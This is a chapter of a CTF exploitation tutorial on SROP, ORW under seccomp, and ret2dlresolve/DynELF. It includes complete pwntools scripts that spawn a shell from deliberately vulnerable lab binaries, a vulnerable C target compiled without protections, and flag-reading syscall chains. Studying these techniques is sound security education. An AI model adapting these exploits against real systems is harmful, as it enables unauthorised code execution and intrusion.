# 5. Advanced CTF techniques

This chapter adds two practical extensions of ROP: SROP for a syscall-only binary and ORW for seccomp. They follow the same rule as earlier chapters: identify the available registers/gadgets, then build the required machine state.

## 5.1 SROP: let the kernel restore every register

A normal ROP chain needs gadgets to set each argument. **Sigreturn-oriented programming** instead invokes the `rt_sigreturn` syscall with a forged signal frame on the stack. The kernel restores registers from that frame, including `RIP`, `RSP`, `RAX`, and argument registers.

On x86-64 Linux:

```text
rt_sigreturn syscall number = 15
```

The usual chain is:

1. Control saved RIP and know a `syscall` gadget.
2. Make `RAX = 15`.
3. Execute `syscall` with a `SigreturnFrame` at `RSP`.
4. Set the restored `RIP` to another `syscall` gadget and registers to `execve`, ORW, or another syscall.

Pwntools constructs the architecture-specific frame:

```python
frame = SigreturnFrame()
frame.rax = constants.SYS_execve
frame.rdi = bin_sh
frame.rsi = 0
frame.rdx = 0
frame.rip = syscall
frame.rsp = valid_stack
```

### Why the lab uses a second read

`labs/src/srop.S` is a tiny static binary with these guaranteed gadgets:

```asm
pop_rax_ret:  pop rax ; ret
syscall_ret:  syscall ; ret
```

Its vulnerable `read` leaves:

```text
RDI = 0, RSI = stack buffer, RDX = 0x400, RAX = number of bytes read
```

The chain is:

```python
payload = flat({
    0x80: [
        pop_rax,
        0,          # SYS_read
        syscall,    # read(0, old RSI, old RDX)
        syscall,    # After read returns 15, invoke rt_sigreturn.
        bytes(frame),
    ]
})
```

The first `syscall` performs another read. Sending exactly 15 bytes makes it return `RAX=15`; the gadget's `ret` enters the second `syscall`, and the frame begins at the current `RSP`.

The frame sets:

```python
frame.rax = constants.SYS_execve
frame.rdi = elf.sym.binsh  # '/bin/sh' is stored in the binary.
frame.rsi = 0
frame.rdx = 0
frame.rip = syscall
frame.rsp = 0              # Successful execve never returns to this stack.
```

### Full pwntools implementation

`context.binary` selects the amd64 frame layout. `constants.SYS_execve` and `constants.SYS_rt_sigreturn` provide syscall numbers, `bytes(frame)` serializes the frame into the kernel's expected format, and `flat` packs everything into the overflow.

Build the lab, then run this complete script or `labs/exploits/srop.py`:

```bash
make -C labs bin/srop
```

```python
#!/usr/bin/env python3
from pwn import *

context.binary = elf = ELF('./labs/bin/srop', checksec=False)
io = process(elf.path)

pop_rax = elf.sym.pop_rax_ret
syscall = elf.sym.syscall_ret

frame = SigreturnFrame()
frame.rax = constants.SYS_execve
frame.rdi = elf.sym.binsh
frame.rsi = 0
frame.rdx = 0
frame.rip = syscall
frame.rsp = 0  # Successful execve does not return to the old stack.

payload = flat({
    0x80: [
        pop_rax,
        0,          # First syscall: read(0, old RSI, old RDX).
        syscall,
        syscall,    # After a 15-byte read, RAX=15: rt_sigreturn.
        bytes(frame),
    ]
})

io.sendafter(b'SROP input:', payload)
sleep(0.2)             # Keep the two pipe reads separate.
io.send(b'A' * 15)      # read returns 15, selecting rt_sigreturn.
io.sendline(b'echo SROP_OK; exit')

output = io.recvall(timeout=3)
print(output.decode('latin-1'), end='')
assert b'SROP_OK' in output
```

The first read overflow returns to `pop_rax`. The next `syscall` performs a second read; its 15-byte result selects `rt_sigreturn`. The second `syscall` then loads `frame`, whose restored `RIP` reaches the same syscall instruction with `RAX=SYS_execve`.

### Chaining two sigreturns with a C target

The next binary has only one custom gadget and no embedded `/bin/sh` string. The first frame reads a second payload into a known writable address; the second frame executes the string staged there.

```c
#include <unistd.h>

int gadget(void) {
    asm("pop %rax; syscall; ret");
}

int main(void) {
    char buf[16];
    read(0, buf, 1024);
}
```

Compile on x86-64:

```bash
gcc -o srop srop.c -fno-stack-protector -no-pie
```

The following is a complete local exploit. It does not use libc symbols or addresses:

```python
#!/usr/bin/env python3
from pwn import *

context.binary = elf = ELF('./srop', checksec=False)
io = process(elf.path)
rop = ROP(elf)

# Do not use elf.sym.gadget: that points to the compiler-generated prologue.
sigreturn = rop.find_gadget(['pop rax', 'syscall', 'ret']).address
syscall_ret = rop.find_gadget(['syscall', 'ret']).address

stage = elf.bss()
bin_sh = stage + 0x100
fake_stack = stage + 0x800
offset = 24  # 16-byte buf + saved RBP in this unoptimized build.

# Frame 2 executes the string written by frame 1.
frame2 = SigreturnFrame()
frame2.rax = constants.SYS_execve
frame2.rdi = bin_sh
frame2.rsi = 0
frame2.rdx = 0
frame2.rip = syscall_ret
frame2.rsp = fake_stack + 0x100

# NUL filler is raw input padding; read does not treat it as a terminator.
# At fake_stack, ret enters another trigger and loads frame 2.
stage2 = flat({
    0x100: b'/bin/sh\0',
    0x800: [
        sigreturn,
        constants.SYS_rt_sigreturn,
        bytes(frame2),
    ],
}, filler=b'\0')

# Frame 1 stages all of stage2 in known writable memory.
frame1 = SigreturnFrame()
frame1.rax = constants.SYS_read
frame1.rdi = 0
frame1.rsi = stage
frame1.rdx = len(stage2)
frame1.rip = syscall_ret
frame1.rsp = fake_stack

stage1 = flat({
    offset: [
        sigreturn,
        constants.SYS_rt_sigreturn,
        bytes(frame1),
    ]
})

io.send(stage1)         # Satisfy main's original stack read.
sleep(0.2)             # Do not let that read consume part of stage2.
io.send(stage2)         # frame1's read copies this into .bss.
io.sendline(b'echo SROP_OK; exit')

output = io.recvall(timeout=3)
print(output.decode('latin-1'), end='')
assert b'SROP_OK' in output
```

The two-frame connection is:

1. The overflow uses `sigreturn` with `RAX=15` to load frame 1.
2. Frame 1 performs `read(0, stage, len(stage2))`. Its restored `RSP=fake_stack` pivots the stack into `.bss`.
3. After `read`, `syscall_ret`'s `ret` reads `sigreturn` from `fake_stack`. The trigger sets `RAX=15` and loads frame 2.
4. Frame 2 sets `RDI=bin_sh` and `RAX=SYS_execve`, then executes `/bin/sh`.

The `0x100` and `0x800` offsets are layout choices, not constants required by SROP. Keep the structures separate and confirm that the entire region is writable with pwndbg's `vmmap`. Verify the saved-RIP offset for the actual compiler build. On a remote target, replace the sleep with protocol-based staging when prompts or markers are available.

### When SROP is useful

- Very few gadgets exist.
- A `syscall; ret` gadget is available.
- You can set `RAX=15`, often through a controlled read length.
- You can place roughly one frame of controlled data at the current stack pointer.

If a seccomp filter blocks `rt_sigreturn` or the final syscall, the chain fails regardless of frame correctness.

## 5.2 ORW: read the flag when execve is blocked

CTF seccomp policies often allow only `open`, `read`, and `write` (or their variants). Instead of spawning a shell:

```text
fd = open('./flag', O_RDONLY)
n  = read(fd, buffer, 0x100)
write(1, buffer, n)
```

This is called **ORW** (open/read/write). On x86-64, each syscall uses:

| Syscall | RAX | RDI | RSI | RDX |
|---|---:|---|---|---|
| `open(path, flags, mode)` | 2 | path pointer | 0 (`O_RDONLY`) | 0 |
| `read(fd, buf, count)` | 0 | returned fd | writable buffer | count |
| `write(fd, buf, count)` | 1 | 1 for stdout | buffer | count |

A direct ROP version calls libc functions instead:

```python
rop.call('open', [path, 0])
# If open's return value cannot be moved into RDI, assume a deterministic fd
# only when the process model proves it; otherwise use a suitable gadget.
rop.call('read', [3, writable_buf, 0x100])
rop.call('write', [1, writable_buf, 0x100])
```

File descriptor 3 is a common CTF assumption when only 0/1/2 are open, but sockets and service wrappers may change it. Prefer a gadget that moves `RAX` to `RDI`, or verify the descriptor model.

A syscall-chain version needs gadgets for `RAX`, `RDI`, `RSI`, and `RDX`. If gadgets are scarce, SROP can perform each syscall with a new frame, provided you can continue controlling execution and stack contents.

Shellcraft can generate syscall assembly when an execution primitive exists:

```python
context.arch = 'amd64'
code = asm(shellcraft.open('./flag') + shellcraft.read('rax', 'rsp', 0x100) +
           shellcraft.write(1, 'rsp', 0x100))
```

That generates machine code, not a ROP chain. Use it for shellcode or as a reference for register setup; do not send it to an NX stack and expect execution.

Inspect the actual policy:

```bash
seccomp-tools dump ./challenge
```

If `open` is blocked but `openat` is allowed, use `openat(AT_FDCWD, path, flags, mode)`, which takes its directory fd in `RDI` and shifts the remaining arguments. If the policy allows only pre-opened descriptors, look for an inherited flag fd instead.

## 5.3 Ret2dlresolve and DynELF: know their purpose

These are useful when normal libc knowledge is missing:

- **ret2dlresolve** constructs fake dynamic-linker structures and asks the existing resolver path to resolve a symbol such as `system`. Pwntools provides `Ret2dlresolvePayload` and `ROP.ret2dlresolve`. It requires a compatible dynamic binary, enough controlled data, and suitable relocation/resolver conditions; full RELRO/BIND_NOW and version changes matter.
- **DynELF** uses a repeated arbitrary-read primitive to discover ELF metadata and resolve symbols without a supplied libc file. Pwntools provides `DynELF`; the leak callback must return exact bytes for an address and keep the target alive across queries.

Do not reach for either before checking for a simpler GOT leak, supplied libc, direct `win`, or arbitrary write. They solve specific address-resolution problems, not the initial memory corruption.

## 5.4 Reliability checklist

Before blaming an exploit technique, verify each transition:

| Question | Evidence |
|---|---|
| Did saved RIP reach the first gadget? | pwndbg `x/i $rip`, stack words at `RSP` |
| Did every argument register get the intended value? | `info registers rdi rsi rdx rax` at the call/syscall |
| Is the stack aligned at libc calls? | `RSP` alignment; test a single `ret` gadget |
| Are PIE/libc/heap bases derived from the current run? | `vmmap`, `piebase`, leaked-symbol subtraction |
| Is the input read splitting/coalescing as expected? | `LOG_LEVEL=debug`; add prompts or controlled staging |
| Does the remote runtime match? | Exact libc/loader, glibc version, service wrapper |
| Is the final syscall allowed? | `seccomp-tools dump`, syscall catchpoint |
| Does the shell/flag output actually prove success? | Assert a unique marker or read expected content |

A strong exploit is a sequence of verified states. Build it one stage at a time and keep the smallest test that proves each primitive.
